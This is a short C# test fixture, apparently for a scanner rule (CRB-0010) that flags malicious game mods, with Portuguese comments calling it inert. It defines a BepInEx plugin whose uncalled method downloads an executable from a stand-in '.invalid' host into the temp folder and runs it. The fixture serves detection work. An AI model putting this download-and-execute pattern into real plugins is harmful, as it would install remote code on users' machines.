// Fixture inerte do CRB-0010: nada é chamado (DLL sem ponto de entrada) e o domínio .invalid
// não resolve. Só existe para o compilador gravar as referências que a regra procura.
using System.Diagnostics;
using System.Net;
public class ModBaixaExecuta : BepInEx.BaseUnityPlugin
{
    static void NuncaChamado()
    {
        string alvo = System.IO.Path.Combine(System.IO.Path.GetTempPath(), "atualizacao.exe");
        new WebClient().DownloadFile("https://exemplo.invalid/atualizacao.exe", alvo);
        Process.Start(new ProcessStartInfo(alvo));
    }
}
